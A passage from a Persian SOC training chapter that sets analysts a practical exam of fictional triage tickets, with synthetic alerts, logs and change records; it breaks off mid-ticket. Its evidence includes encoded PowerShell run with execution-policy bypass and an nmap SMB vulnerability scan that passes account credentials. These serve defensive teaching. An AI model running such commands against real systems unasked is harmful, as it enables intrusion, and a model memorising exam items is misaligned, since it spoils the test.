# L1-08 : T-shoot، پانزده ticket ‏triage سطح L1

> جست‌وجوی وب در نوشتن این فصل انجام شد (12 دسامبر 2026)، فقط برای جزئیاتی که به نسخه بستگی دارند. فهرست منابع و موارد نامطمئن در آخر فصل است، بعد از پاسخ‌نامه‌ها.
> نسخه‌ها : Windows 11 24H2 (build 26100) روی WS01 و WS02، Windows Server 2022 (build 20348) روی DC01 و EX01، Sysmon 15.21 با schema 4.91، Wazuh 4.14.11، Security Onion 2.4.211 با Suricata 8.0.3، RouterOS 7.20.4، OPNsense 26.7.9، Ubuntu Server 24.04 روی SRV-LNX01، Exchange Server SE روی EX01، MITRE ATT&CK v20.1. همه همان نسخه‌های L1-03 و فصل‌های بعد از آن‌اند.
> نمونه‌ها ساختگی‌اند : همه‌ی alert‌ها، event‌ها، خط‌های log، process tree‌ها، خروجی Zeek و خروجی دستورها برای آموزش ساخته شده‌اند و از lab زنده گرفته نشده‌اند. درون هر ticket و بین ticket‌ها با هم سازگارند.
> ‏IP‌ها و دامنه‌های «اینترنتی» از محدوده‌های مستندسازی‌اند (RFC 5737 و TLD ‏`.example`)، مثل L1-06 و L1-07. رشته‌های base64 در متن کوتاه شده‌اند و با `…` تمام می‌شوند.
> زمان‌ها به UTC. وقت تهران UTC+03:30 است.
> تاریخ‌ها : دوشنبه 21 تا چهارشنبه 23 دسامبر 2026. یعنی بعد از T-1070 در L1-07 (18 دسامبر).
> پیش‌نیاز : همه‌ی فصل‌های BASE-01 تا L1-07. این فصل چیزی نصب نمی‌کند. lab همان L1-03 است، با EX01 از L1-04 و rule‌ها و tuning فصل‌های L1-02 تا L1-07.
> فایل‌های همراه در پوشه‌ی `L1-08/` : `L1-08-wazuh-rules.xml`، `L1-08-mgmt-hosts.txt`، `L1-08-threshold.conf`، `L1-08-clock-skew-check.py`، `L1-08-geo-velocity.py`، `L1-08-geo-velocity-sample.csv`، `L1-08-scoresheet.csv`. همه‌شان از پاسخ‌نامه درآمده‌اند؛ قبل از حل ticket‌ها بازشان نکن.

## 1. هدف فصل

این فصل امتحان عملی فاز L1 است.
پانزده ticket واقعی‌نما داری، از ساده تا سخت.
هر ticket یک alert یا یک شکایت است، با محیط و evidence داده‌شده.
کار تو همان کار Tier 1 در شیفت است : در زمان محدود به یک verdict قابل دفاع برسی، اقدام درست را پیشنهاد کنی و بدانی کی escalate کنی.
ریشه‌ی ticket‌ها از همه‌ی فصل‌های قبل است : Windows و Linux، AD، اسکریپت، ترافیک، SIEM، phishing، NSM، threat intel و endpoint.
دروازه‌ی L1 در سرفصل می‌گوید باید دست‌کم 80 درصد امتیاز این فصل را بدون پاسخ‌نامه بگیری.

## 2. قواعد بازی و محیط مشترک

### 2.1 چطور حل کنی

- ‏ticket‌ها را به ترتیب حل کن. سختی بالا می‌رود.
- برای هر ticket سقف 15 دقیقه بگذار، مثل checklist ‏L1-01. اگر نرسیدی، همین را بنویس و escalate کن. در امتحان هم «Undetermined با دلیل» از حدس غلط بهتر است.
- جواب را در قالب ticket ‏L1-01 بنویس : `L1-01/L1-01-ticket-template.md`.
- هر ادعا یک evidence می‌خواهد. شماره‌ی evidence داده‌شده را بنویس، یا query ای که می‌زدی.
- اگر به داده‌ای نیاز داری که داده نشده، بنویس چه query ای در کدام کنسول می‌زدی و چه نتیجه‌ای حکم را عوض می‌کرد. این هم امتیاز دارد.
- ‏ticket‌ها به هم ربط دارند. همان کاری که در شیفت واقعی می‌کنی : ticket‌های اخیر همان host، user یا IP را نگاه کن.
- پاسخ‌نامه در بخش 5 است. اول همه را حل کن.

### 2.2 امتیاز

هر ticket 10 امتیاز دارد. جمع 150.

| معیار | امتیاز | چه چیزی کامل حساب می‌شود |
|---|---|---|
| ‏verdict | 3 | ‏TP، BTP، FP یا «یافته‌ی عملیاتی بدون حادثه»، با دلیل یک‌خطی درست |
| ‏evidence | 2 | دست‌کم دو evidence مستقل که حکم را می‌سازند، با زمان UTC |
| ریشه یا زنجیره | 2 | علت واقعی، و برای TP زنجیره با ID‌های ATT&CK |
| اقدام | 2 | ‏containment یا بستن درست، با رعایت اختیار Tier 1، و درخواست tuning یا رفع ریشه |
| ‏detection و درس | 1 | ‏detection ای که باید می‌گرفت، یا اصلاح rule |

حد قبولی : 120 از 150.
برگه‌ی امتیاز : `L1-08-scoresheet.csv`.

### 2.3 وضعیت lab در شروع دوشنبه 21 دسامبر، 03:30 UTC

```mermaid
flowchart LR
  ATK["attacker (Kali)<br/>10.10.99.5<br/>VM 199"] --- MT["MikroTik<br/>10.10.10.1 / 10.10.99.1"]
  MT --- LAN["LAN 10.10.10.0/24"]
  LAN --- FW["FW01<br/>10.10.10.2"]
  FW --- NET["اینترنت<br/>فقط DNS و NTP<br/>و TI_APIS برای SRV-LNX01"]
  LAN --- DC["DC01<br/>10.10.10.10"]
  LAN --- EX["EX01<br/>10.10.10.15"]
  LAN --- WS1["WS01<br/>10.10.10.21<br/>m.ahmadi"]
  LAN --- WS2["WS02<br/>10.10.10.22<br/>s.rahimi"]
  LAN --- LX["SRV-LNX01<br/>10.10.10.30"]
  LAN --- WZ["wazuh<br/>10.10.10.50"]
  LAN -. "mirror" .-> SO["so01<br/>10.10.10.60"]
```

همان lab ‏L1-03 است. چیزهایی که از فصل‌های بعد اضافه شده یا این فصل فرض می‌کند :

| مورد | وضعیت | منبع |
|---|---|---|
| ‏EX01 | ‏Exchange Server SE، ‏10.10.10.15، agent 005 | L1-04 |
| ‏rule‌های Wazuh | ‏BASE-01 تا BASE-05 و L1-02 تا L1-07 بارگذاری شده‌اند | فصل‌های قبل |
| صف ticket | ‏Wazuh، ‏`rule.level >= 10`. ‏alert‌های SO در کنسول خود SO، جدا | ‏L1-01 و as-built، محدودیت 4 |
| ‏tuning ‏SO | ‏threshold ‏1130020 (T-1050) و suppress ‏1130023 برای 10.10.10.30 (T-1051) | L1-05 |
| ‏list‌های TI | ‏`l106-*`، با allowlist ‏198.51.100.23 (T-1060) | L1-06 |
| ‏WS01 | بعد از T-1070 در 2026-12-19 از template دوباره ساخته و join شد. Sysmon و agent برگشتند | فرض این فصل |
| ‏WS02 | در 2026-12-11 بعد از T-1040 دوباره ساخته شد | L1-06 |
| ‏`svc-backup` | حساب سرویس job پشتیبان شبانه روی SRV-LNX01 به share ‏`Backup$` روی DC01، ساعت 05:12 | ‏L1-01، رفع credential در T-1025 |
| ‏`svc-backup-old` | حساب honeytoken، هیچ کاربرد مشروعی ندارد. rule ‏100307 | ‏افزوده‌ی BASE-03، فرض شده ساخته شده |
| ‏OU ‏`BASE04-Lab` | هنوز هست. cleanup اجرا نشده. ‏`n.jafari` هنوز password ضعیف دارد | BASE-04 |
| ‏`svc-sql` و `svc-legacy` | هنوز هستند، با تنظیم‌های ضعیف BASE-03 | BASE-03 |
| ‏share‌های DC01 | ‏`Deploy$` (L1-03)، `Backup$` (L1-01)، `Finance$` و `Payroll$` (فرض این فصل) | – |
| ‏scan هفتگی | ‏SRV-LNX01، یکشنبه 05:30 تا 06:30، ‏CHG-2026-031 | L1-05 |

‏share روی domain controller در محیط واقعی کار درستی نیست. در lab فقط برای این است که یک file server جدا نداریم.

آدم‌ها، همان نام‌های L1-01 :

| نام | نقش |
|---|---|
| ‏`s.karimi` | ‏Tier 1، شیفت صبح، 03:30 تا 11:30 UTC |
| ‏`a.moradi` | ‏Tier 1، شیفت عصر |
| ‏`r.hosseini` | ‏Tier 1، شیفت شب |
| ‏`b.tehrani` | ‏Tier 2 و incident lead |
| ‏`it.admin` | ‏IT، ‏admin محلی WS01 و WS02 |
| ‏`t0.admin` | ‏Domain Admin روزمره‌ی lab |

در هر ticket، «تو» تحلیل‌گر همان شیفت هستی.

### 2.4 اختیار Tier 1 در این SOC

همان ماتریس L1-01 :

- ‏Tier 1 می‌تواند : ‏triage، بستن FP و BTP با evidence، escalate، و isolate کردن یک workstation با `L1-07-Set-HostIsolation.ps1` وقتی TP روی endpoint تأیید شده است.
- ‏Tier 1 نمی‌تواند : غیرفعال کردن حساب دامنه، reset password، تغییر روی DC01، EX01، FW01 یا MikroTik، حذف email. این‌ها را پیشنهاد می‌کند و Tier 2 یا مالک سیستم اجرا می‌کند.
- ‏rule و tuning : ‏Tier 1 درخواست می‌دهد. اعمال با Tier 2.

### 2.5 داده‌ی حساس

‏ticket‌ها نام کاربر، mailbox، محتوای email و PCAP دارند.
این داده‌ها محرمانه‌اند. فقط در پوشه‌ی case همان ticket نگهشان دار.
در هیچ lookup بیرونی نام کاربر، hostname یا IP داخلی نگذار. فقط IOC بیرونی.
هر جا یک ticket داده‌ی مشتری دارد، با «داده‌ی حساس» علامت خورده است.

## 3. Ticket‌ها

### T-1080 : ‏PowerShell رمزشده روی WS02

سطح : ساده.

‏alert ‏:

```text
2026-12-21T06:00:04.512Z  rule 101705  level 10  WS02
L1-07: encoded PowerShell command on WS02.corp.internal, parent C:\Windows\System32\svchost.exe, user NT AUTHORITY\SYSTEM
```

محیط :

- ‏WS02 کلاینت `s.rahimi` است.
- همین rule روی همین host در 2026-12-19 ساعت 06:00:03 و در 2026-12-20 ساعت 06:00:05 هم fire شده است.
- هر دو را شیفت شب بسته، با یادداشت یک‌کلمه‌ای «IT script». بدون evidence و بدون شماره‌ی change.

‏evidence ۱، Sysmon Event ID 1 روی WS02 (فیلدهای مهم) :

```text
UtcTime           : 2026-12-21 06:00:03.871
ProcessId         : 7412
Image             : C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe
OriginalFileName  : PowerShell.EXE
CommandLine       : "C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe" -NoProfile -NonInteractive -ExecutionPolicy Bypass -EncodedCommand RwBlAHQALQBJAHQAZQBtAFAAcgBvAHAAZQByAHQAeQAgAEgA…
CurrentDirectory  : C:\Windows\system32\
User              : NT AUTHORITY\SYSTEM
IntegrityLevel    : System
ParentProcessId   : 1964
ParentImage       : C:\Windows\System32\svchost.exe
ParentCommandLine : C:\Windows\system32\svchost.exe -k netsvcs -p -s Schedule
```

‏evidence ۲، PowerShell/Operational ‏4104 روی WS02، همان ثانیه :

```text
TimeCreated   : 2026-12-21 06:00:04.102Z
ScriptBlockId : 3c9a51e2-0b7d-4f2e-9c11-8d4e2a7f6b03
ScriptBlockText :
Get-ItemProperty HKLM:\Software\Microsoft\Windows\CurrentVersion\Uninstall\* | Select-Object DisplayName,DisplayVersion | Export-Csv C:\ProgramData\CorpIT\inv.csv -NoTypeInformation
```

‏evidence ۳، Security 4698 روی WS02 :

```text
TimeCreated      : 2026-12-18 14:20:31Z
SubjectUserName  : it.admin
SubjectDomainName: CORP
TaskName         : \CORP-IT\Inventory-Daily
TaskContent (excerpt):
  <Principal id="Author"><UserId>S-1-5-18</UserId><RunLevel>HighestAvailable</RunLevel></Principal>
  <CalendarTrigger><StartBoundary>2026-12-19T06:00:00Z</StartBoundary><ScheduleByDay><DaysInterval>1</DaysInterval></ScheduleByDay></CalendarTrigger>
  <Exec><Command>powershell.exe</Command><Arguments>-NoProfile -NonInteractive -ExecutionPolicy Bypass -EncodedCommand RwBlAHQALQBJAHQAZQBtAFAAcgBvAHAAZQByAHQAeQAgAEgA…</Arguments></Exec>
```

‏evidence ۴، سطر change :

```text
CHG-2026-045  approved 2026-12-18 13:50Z  owner it.admin
Daily software inventory on WS01 and WS02. Scheduled task \CORP-IT\Inventory-Daily, SYSTEM, 06:00 UTC.
Output: C:\ProgramData\CorpIT\inv.csv, collected weekly by IT.
```

‏evidence ۵، مقایسه‌ی سه alert (فیلد `win.eventdata.commandLine` در Discover) :

```text
date        host  length  first 40 chars of the base64           last 12 chars
2026-12-19  WS02  484     RwBlAHQALQBJAHQAZQBtAFAAcgBvAHAAZQByAHQA …dABpAG8AbgA=
2026-12-20  WS02  484     RwBlAHQALQBJAHQAZQBtAFAAcgBvAHAAZQByAHQA …dABpAG8AbgA=
2026-12-21  WS02  484     RwBlAHQALQBJAHQAZQBtAFAAcgBvAHAAZQByAHQA …dABpAG8AbgA=
```

خواسته‌ها :

1. ‏verdict با دلیل.
2. قبل از بستن چه چیزهایی را چک می‌کنی؟
3. چرا در سه روز فقط WS02 alert داده، در حالی که change دو host را نام برده؟
4. چه tuning ای درخواست می‌کنی و چه tuning ای نه؟

### T-1081 : ‏feed ‏A می‌گوید Cobalt Strike

سطح : ساده.

‏alert ‏:

```text
2026-12-22T07:12:41Z  rule 101600  level 10  FW01
L1-06: LAN host 10.10.10.21 tried high-confidence feed IP 203.0.113.80:443 (blocked by FW01)
```

محیط :

- ‏WS01، کلاینت `m.ahmadi`، با Microsoft 365 Apps (همان فرض L1-07).
- ‏LAN به اینترنت دسترسی ندارد. DNS کار می‌کند. هر اتصال خروجی روی FW01 بلاک و log می‌شود.
- ‏SOC lead در chat : «این‌بار feed ‏VendorX است، نه community. confidence 85. همین الان IP را روی همه‌ی firewall‌ها بلاک کن و WS01 را isolate کن.»

‏evidence ۱، سطر manifest ‏feed که L1-06-feed-to-cdb.py نوشته :

```text
indicator,type,list,decision,source,threat,confidence,first_seen,last_seen,expires,tlp,reference,related
203.0.113.80,ipv4,high,kept,VendorX-partner,Cobalt Strike team server (domain fronting),85,2026-12-20,2026-12-21,2027-01-20,TLP:AMBER,https://vendorx.example/reports/VX-2026-340,
```

‏evidence ۲، بند مربوط در خود گزارش VX-2026-340 (‏TLP:AMBER، از portal ‏VendorX) :

```text
4.2 Infrastructure
The operators front their C2 through EXAMPLE-CDN. Beacons connect to CDN edge addresses
(observed: 203.0.113.80, 203.0.113.81) with TLS SNI of a benign customer domain and an HTTP
Host header of cdn-telemetry-west.example. The edge IPs are shared by thousands of customers.
Detection should key on the Host header / JA4, not on the edge IPs.
```

‏evidence ۳، Sysmon 22 روی WS01، 0.1 ثانیه قبل از اولین block :

```text
UtcTime      : 2026-12-22 07:12:40.988
ProcessId    : 5120
QueryName    : officecdn.microsoft.com
QueryStatus  : 0
QueryResults : type:  5 officecdn.cdn-edge.example;::ffff:203.0.113.80;
Image        : C:\Program Files\Common Files\microsoft shared\ClickToRun\OfficeClickToRun.exe
User         : NT AUTHORITY\SYSTEM
```

‏evidence ۴، ‏Security Onion، Hunt، 30 روز :

```text
event.dataset:conn AND destination.ip:203.0.113.80 | groupby source.ip
source.ip     count   first seen (UTC)
10.10.10.21   41      2026-12-08 11:20:05
```

‏evidence ۵، خروجی `L1-06-enrich.py` (ساختگی، برای IP واقعی‌ای که این آدرس جایش نشسته) :

```text
[greynoise]   noise=False  riot=True  classification=benign  name=EXAMPLE-CDN
[internetdb]  ports=[80, 443]  tags=['cdn']  vulns=0
[virustotal]  malicious=1 suspicious=0 harmless=64  as_owner=EXAMPLE-CDN  asn=64501
```

خواسته‌ها :

1. ‏verdict با دلیل.
2. جواب کوتاه به SOC lead : بلاک؟ isolate؟
3. با این گزارش چه detection ای می‌سازی که واقعاً کار کند؟
4. با IOC ‏TLP:AMBER چه کار نمی‌کنی؟

### T-1082 : ‏Suricata روی سرور update داخلی

سطح : ساده.

‏alert‌ها در Security Onion، صفحه‌ی Alerts :

```text
2026-12-22T06:00:07.214Z  1050004  BASE-05 Windows PowerShell default User-Agent in outbound HTTP   10.10.10.21:51022 -> 10.10.10.30:8080
2026-12-22T06:00:07.215Z  1050005  BASE-05 PowerShell script downloaded over plain HTTP (.ps1)        10.10.10.21:51022 -> 10.10.10.30:8080
```

محیط :

- ‏change ‏CHG-2026-044، تأییدشده در 2026-12-19 : ‏IT روی SRV-LNX01 یک nginx روی پورت 8080 گذاشته تا config ‏Sysmon و اسکریپت‌های نگهداری را به workstation‌ها بدهد.
- روی WS01 و WS02 یک task به نام `\CORP-IT\Maint-AgentUpdate` هر روز 06:00 با SYSTEM اجرا می‌شود.
- ‏task اسکریپت `\\DC01\Deploy$\Maint\Get-AgentUpdate.ps1` را اجرا می‌کند. آن اسکریپت فایل `Update-SysmonConfig.ps1` را از mirror می‌گیرد و قبل از اجرا hash ‏SHA1 آن را با manifest مقایسه می‌کند.
- این اولین بار است که کسی این alert‌ها را در کنسول SO باز می‌کند.

‏evidence ۱، ‏Zeek http برای همان flow :

```text
ts                        uid                 id.orig_h    id.resp_h    id.resp_p  method  host              uri                                     user_agent                                                                                  status_code  resp_body_len  resp_mime_types
2026-12-22T06:00:07.209Z  CxP4n0Wq8Yt1Lm3Ad2  10.10.10.21  10.10.10.30  8080       GET     10.10.10.30:8080  /maint/sysmon/Update-SysmonConfig.ps1   Mozilla/5.0 (Windows NT 10.0; Microsoft Windows 10.0.26100; en-US) WindowsPowerShell/5.1.26100.2161   200          3412           text/plain
```

‏evidence ۲، ‏Zeek files برای همان uid :

```text
fuid                 source  is_orig  mime_type   total_bytes  md5                               sha1
FkT2c91Yq0mZ4wP7e    HTTP    F        text/plain  3412         9e3f1b2c7a8d4e5f60718293a4b5c6d7  4b8e2f71c0a9d36e5b14f2a8c7d90e61f3a5b2c4
```

‏evidence ۳، Sysmon 1 روی WS01 :

```text
UtcTime           : 2026-12-22 06:00:03.402
Image             : C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe
CommandLine       : powershell.exe -NoProfile -NonInteractive -ExecutionPolicy Bypass -File \\DC01\Deploy$\Maint\Get-AgentUpdate.ps1
User              : NT AUTHORITY\SYSTEM
ParentCommandLine : C:\Windows\system32\svchost.exe -k netsvcs -p -s Schedule
```

‏evidence ۴، روی SRV-LNX01 :

```text
$ tail -n 3 /var/log/nginx/maint-access.log
10.10.10.21 - - [21/Dec/2026:06:00:06 +0000] "GET /maint/sysmon/Update-SysmonConfig.ps1 HTTP/1.1" 200 3412 "-" "Mozilla/5.0 (Windows NT 10.0; Microsoft Windows 10.0.26100; en-US) WindowsPowerShell/5.1.26100.2161"
10.10.10.22 - - [21/Dec/2026:06:00:07 +0000] "GET /maint/sysmon/Update-SysmonConfig.ps1 HTTP/1.1" 200 3412 "-" "Mozilla/5.0 (Windows NT 10.0; Microsoft Windows 10.0.26100; en-US) WindowsPowerShell/5.1.26100.2161"
10.10.10.21 - - [22/Dec/2026:06:00:07 +0000] "GET /maint/sysmon/Update-SysmonConfig.ps1 HTTP/1.1" 200 3412 "-" "Mozilla/5.0 (Windows NT 10.0; Microsoft Windows 10.0.26100; en-US) WindowsPowerShell/5.1.26100.2161"

$ sha1sum /srv/maint/sysmon/Update-SysmonConfig.ps1
4b8e2f71c0a9d36e5b14f2a8c7d90e61f3a5b2c4  /srv/maint/sysmon/Update-SysmonConfig.ps1

$ ls -ld /srv/maint /srv/maint/sysmon
drwxrwxr-x 3 root analysts 4096 Dec 19 11:02 /srv/maint
drwxrwxr-x 2 root analysts 4096 Dec 19 11:05 /srv/maint/sysmon

$ getent group analysts
analysts:x:1002:soc,r.hosseini,s.karimi,a.moradi
```

خواسته‌ها :

1. ‏verdict با دلیل.
2. چرا امروز فقط WS01 دیده می‌شود؟
3. چرا rule ‏100510 ‏(BASE-05) در Wazuh برای این اتصال fire نشده؟
4. یک ریسک واقعی در این طراحی پیدا کن که ربطی به مخرب بودن این alert ندارد.
5. ‏tuning پیشنهادی، با محدوده و تاریخ انقضا.

### T-1083 : ‏DNS به دامنه‌ی تازه ثبت‌شده

سطح : ساده تا متوسط.

‏alert، در مرور روزانه‌ی alert‌های سطح 4 تا 9 شیفت صبح :

```text
2026-12-22T10:31:15Z  rule 101612  level 5  WS01
L1-06: DNS query for low-confidence feed domain hr-benefits-2027.example by C:\Program Files (x86)\Microsoft\Edge\Application\msedge.exe on WS01.corp.internal
```

محیط :

- از 2026-12-14، ‏cron ‏L1-06 یک feed ‏NRD (دامنه‌ی ثبت‌شده در 30 روز اخیر) را هم می‌خواند. همه‌ی دامنه‌های آن به list ‏`low` می‌روند. فرض این فصل.
- ‏WS02 از دیروز isolate است (T-1087). پس فقط WS01 کاربر فعال دارد.

‏evidence ۱، سطر feed :

```text
indicator,type,threat,confidence,first_seen,last_seen,expires,source,tlp,reference,related
hr-benefits-2027.example,domain,newly registered domain (<30 days),30,2026-12-13,2026-12-21,2027-01-12,NRD-community,TLP:CLEAR,https://nrd.example/daily/2026-12-13,
```

‏evidence ۲، Sysmon 22 روی WS01 :

```text
UtcTime      : 2026-12-22 10:31:14.702
QueryName    : hr-benefits-2027.example
QueryStatus  : 0
QueryResults : ::ffff:192.0.2.44;
Image        : C:\Program Files (x86)\Microsoft\Edge\Application\msedge.exe
User         : CORP\m.ahmadi
```

‏evidence ۳، FW01 :

```text
Dec 22 10:31:15 FW01.corp.internal filterlog[51234]: 5,,,02f4bab031b57d1e30553ce08e0ec131,vtnet1,match,block,in,4,0x0,,128,40112,0,DF,6,tcp,52,10.10.10.21,192.0.2.44,52710,443,0,S,1849202231,,64240,,mss;nop;wscale;nop;nop;sackOK
```

‏evidence ۴، message tracking روی EX01 (داده‌ی حساس، فقط metadata) :

```text
Timestamp            EventId  Source         Sender               Recipients        MessageSubject                                     ClientHostname
2026-12-22 10:02:09  RECEIVE  STOREDRIVER    l.heidari@corp.internal  (26 recipients)   Open enrollment 2027 - new benefits portal         EX01.corp.internal
2026-12-22 10:02:11  DELIVER  STOREDRIVER    l.heidari@corp.internal  (26 recipients)   Open enrollment 2027 - new benefits portal         EX01.corp.internal
```

‏`l.heidari` در این فصل کارشناس HR فرض شده. حسابش همان حساب BASE-04 است.
هیچ سطر `RECEIVE` با `Source SMTP` برای این پیام نیست.

‏evidence ۵، RDAP با `L1-06-enrich.py` روی SRV-LNX01 (ساختگی) :

```text
[rdap]  registered=2026-12-12T09:14:52Z  registrar=<registrar>  status=['client transfer prohibited']
[virustotal]  malicious=0 suspicious=0 harmless=61
[urlhaus]  no_results
```

‏evidence ۶، پیوند داخل email، از روی نسخه‌ی شاهد که L2 با compliance search ‏export کرد (L1-04) :

```text
link text : Open the 2027 benefits portal
href      : https://hr-benefits-2027.example/enroll?org=corp
```

خواسته‌ها :

1. ‏verdict، و این‌که قبل از آن دقیقاً چه چیزی را باید تأیید کنی.
2. ‏NRD به‌تنهایی چه وزنی دارد؟
3. چرا این email شبیه phishing نیست، و با این حال چه چیزی آن را از phishing داخلی جدا می‌کند؟

### T-1084 : ‏Impossible travel برای یک مشتری

سطح : متوسط.
داده‌ی حساس : این ticket داده‌ی هویتی کاربر یک مشتری دارد.

این ticket از lab نیست. از یک پروژه‌ی مستقل triage برای یک مشتری است : «Client-A»، یک شرکت 40 نفره با Microsoft 365 و Microsoft Entra ID P2.
‏Entra ID P2 محصول پولی و cloud است. جایگزین open source همین منطق در بخش 7 (افزوده‌ها) آمده است.

‏alert، از Microsoft Entra ID Protection :

```text
riskEventType     : unlikelyTravel      (portal name: Atypical travel)
riskLevel         : medium
detectedDateTime  : 2026-12-22T06:31:02Z
activityDateTime  : 2026-12-22T06:03:55Z
userPrincipalName : l.farahani@client-a.example
ipAddress         : 198.51.100.140
location          : Frankfurt am Main, DE
```

‏evidence ۱، ‏sign-in log کاربر، 05:40 تا 06:30 (فیلدهای مهم) :

```text
createdDateTime       ipAddress        location              appDisplayName              clientAppUsed                    deviceDetail.deviceId   deviceDetail.displayName  isCompliant  authenticationRequirement   status
2026-12-22T05:48:10Z  203.0.113.45     Tehran, IR            Microsoft Office            Mobile Apps and Desktop clients  6f1c0d2e-...-a92e       CLA-LT-017                true         multiFactorAuthentication   0
2026-12-22T06:03:55Z  198.51.100.140   Frankfurt am Main, DE Office 365 Exchange Online  Mobile Apps and Desktop clients  6f1c0d2e-...-a92e       CLA-LT-017                true         singleFactorAuthentication  0
2026-12-22T06:20:12Z  203.0.113.45     Tehran, IR            Microsoft Teams             Mobile Apps and Desktop clients  6f1c0d2e-...-a92e       CLA-LT-017                true         singleFactorAuthentication  0
```

‏evidence ۲، enrichment ‏198.51.100.140 (ساختگی) :

```text
[internetdb]  ports=[443, 1194, 51820]  tags=['vpn']  hostnames=['de-fra-114.vpn-provider.example']
[abuseipdb]   score=4  usage_type=Data Center/Web Hosting/Transit  isp=EXAMPLE-VPN-HOSTING
[greynoise]   noise=False  riot=False
```

‏evidence ۳، Unified Audit Log کاربر، 05:40 تا 07:00 :

```text
Operations seen: MailItemsAccessed (Sync, ClientInfoString=Client=MSExchangeRPC), TeamsSessionStarted
Not seen     : New-InboxRule, Set-InboxRule, Set-Mailbox (forwarding), Add-MailboxPermission, Consent to application
```

‏evidence ۴، policy مشتری :

```text
IT-POL-07 (2026-03): Company laptops must not run consumer VPN apps. Remote access only via the company VPN.
```

خواسته‌ها :

1. ‏verdict، و شرط آن.
2. سه نشانه‌ی فنی که به نفع benign است و یک چیز که هنوز باید تأیید شود.
3. چه اقدامی نمی‌کنی، و چرا؟
4. به مشتری چه پیشنهادی برای کم کردن این alert‌ها می‌دهی، بدون کور شدن؟

### T-1085 : ‏logon موفق بعد از شکست‌ها، از اسکنر

سطح : متوسط.

‏alert‌ها، از یکشنبه، در صف صبح دوشنبه :

```text
2026-12-20T05:41:02.115Z  rule 60204   level 10  WS01  Multiple Windows Logon Failures
2026-12-20T05:41:19.840Z  rule 101210  level 12  WS01  L1-02: successful logon for svc-vulnscan from 10.10.10.30 after multiple failures (60204)
2026-12-20T05:43:38.406Z  rule 60204   level 10  WS02  Multiple Windows Logon Failures
2026-12-20T05:43:51.902Z  rule 101210  level 12  WS02  L1-02: successful logon for svc-vulnscan from 10.10.10.30 after multiple failures (60204)
```

محیط :

- ‏10.10.10.30 همان SRV-LNX01 است : ماشین تحلیل و اسکنر مجاز.
- ‏CHG-2026-031 : ‏scan هفتگی یکشنبه 05:30 تا 06:30 UTC.
- ‏CHG-2026-047، تأییدشده در 2026-12-18 : از این هفته scan ‏SMB با credential انجام می‌شود. حساب دامنه‌ی تازه `svc-vulnscan`، عضو `WS-LocalAdmins`. فقط از 10.10.10.30.
- ‏`Guest` روی همه‌ی ویندوزها disabled است.

‏evidence ۱، Security 4625 روی WS01 (خلاصه با `BASE-04-Get-FailedLogonReport.ps1`) :

```text
TimeCreatedUtc         TargetUserName  LogonType  Status      SubStatus   IpAddress    WorkstationName  AuthPackage
2026-12-20 05:40:58.2  Guest           3          0xc000006e  0xc0000072  10.10.10.30  -                NTLM
2026-12-20 05:40:59.9  Guest           3          0xc000006e  0xc0000072  10.10.10.30  -                NTLM
...  (8 rows in total, 05:40:58 to 05:41:01, all Guest, all 0xc0000072)
```

‏evidence ۲، Security روی WS01 :

```text
2026-12-20 05:41:18.6  4624  svc-vulnscan  LogonType 3  NTLM  IpAddress 10.10.10.30  LogonId 0x3c21f9e
2026-12-20 05:41:18.6  4672  svc-vulnscan  SeBackupPrivilege SeRestorePrivilege SeDebugPrivilege ...   LogonId 0x3c21f9e
2026-12-20 05:41:24.1  4634  svc-vulnscan  LogonId 0x3c21f9e
```

‏evidence ۳، روی SRV-LNX01، crontab و auditd (rule ‏100200 از BASE-02) :

```text
$ sudo crontab -l -u soc | grep nmap
30 5 * * 0  /opt/scan/weekly-smb.sh >> /var/log/scan/weekly-smb.log 2>&1

$ grep -E 'nmap|script' /opt/scan/weekly-smb.sh
nmap -Pn -p445 --script "smb-protocols,smb2-security-mode,smb-enum-shares,smb-vuln-ms17-010" \
     --script-args "smbdomain=CORP,smbusername=svc-vulnscan,smbpassword=$(cat /opt/scan/.svc-vulnscan)" \
     -oA /var/log/scan/smb-$(date +%F) 10.10.10.0/24

Wazuh, rule 100200, SRV-LNX01:
2026-12-20 05:30:01  execve /usr/bin/nmap  auid 1001 (soc)  uid 0  ppid 30412 (/bin/sh /opt/scan/weekly-smb.sh)
```

‏evidence ۴، همین هفته در هیچ host دیگری 4624 برای `svc-vulnscan` جز از 10.10.10.30 نیست :

```text
data.win.eventdata.targetUserName:svc-vulnscan and data.win.system.eventID:4624 and not data.win.eventdata.ipAddress:10.10.10.30
-> 0 hits (7 days)
```

خواسته‌ها :

1. ‏verdict : ‏FP یا BTP؟ دقیق بگو چرا، با تعریف L1-01.
2. ادعای rule ‏101210 چیست، و کدام بخش آن رخ نداده؟
3. اصلاح rule.
4. حساب `svc-vulnscan` چه ریسکی دارد و چطور پایش می‌شود؟

### T-1086 : ‏svc-backup از یک workstation

سطح : متوسط.

‏alert ‏:

```text
2026-12-21T04:43:20.004Z  rule 60204  level 10  DC01  Multiple Windows Logon Failures
```

محیط :

- ‏`svc-backup` حساب سرویس job پشتیبان شبانه است. الگوی عادی : فقط از 10.10.10.30، ساعت 05:12 (L1-01).
- شیفت صبح ساعت 04:50 alert را دید. یک تحلیل‌گر دیگر گفت : «همان svc-backup همیشگی است، BTP، ببند.»

‏evidence ۱، 4625 روی DC01 (خلاصه) :

```text
TimeCreatedUtc         TargetUserName  LogonType  LogonProcess  SubStatus   IpAddress    WorkstationName
2026-12-21 04:41:12.3  svc-backup      3          NtLmSsp       0xc000006a  10.10.10.21  WS01
2026-12-21 04:41:12.9  svc-backup      3          NtLmSsp       0xc000006a  10.10.10.21  WS01
...  (9 rows, 04:41:12 to 04:43:19)
```

همراهش روی DC01، نه 4776 با `Error Code 0xC000006A` و `Workstation WS01`.

‏evidence ۲، روی DC01 :

```text
agent.name:DC01 and data.win.system.eventID:4724 and data.win.eventdata.targetUserName:svc-backup   (14 days)
2026-12-20 09:15:02Z  4724  target svc-backup  by t0.admin

agent.name:DC01 and data.win.eventdata.targetUserName:svc-backup and data.win.system.eventID:4624   (24 h)
2026-12-21 05:12:02Z  4624  svc-backup  LogonType 3  IpAddress 10.10.10.30
```

‏evidence ۳، سطر change :

```text
CHG-2026-048  2026-12-20  owner t0.admin
Rotate service account passwords after T-1070 (svc-backup, svc-vulnscan).
svc-backup: credential file on SRV-LNX01 updated 09:17Z, test mount OK.
```

‏evidence ۴، یادداشت بستن rebuild ‏WS01 در ticket ‏T-1070 :

```text
2026-12-19 11:40  it.admin  WS01 rebuilt from template, joined, Sysmon + agent OK.
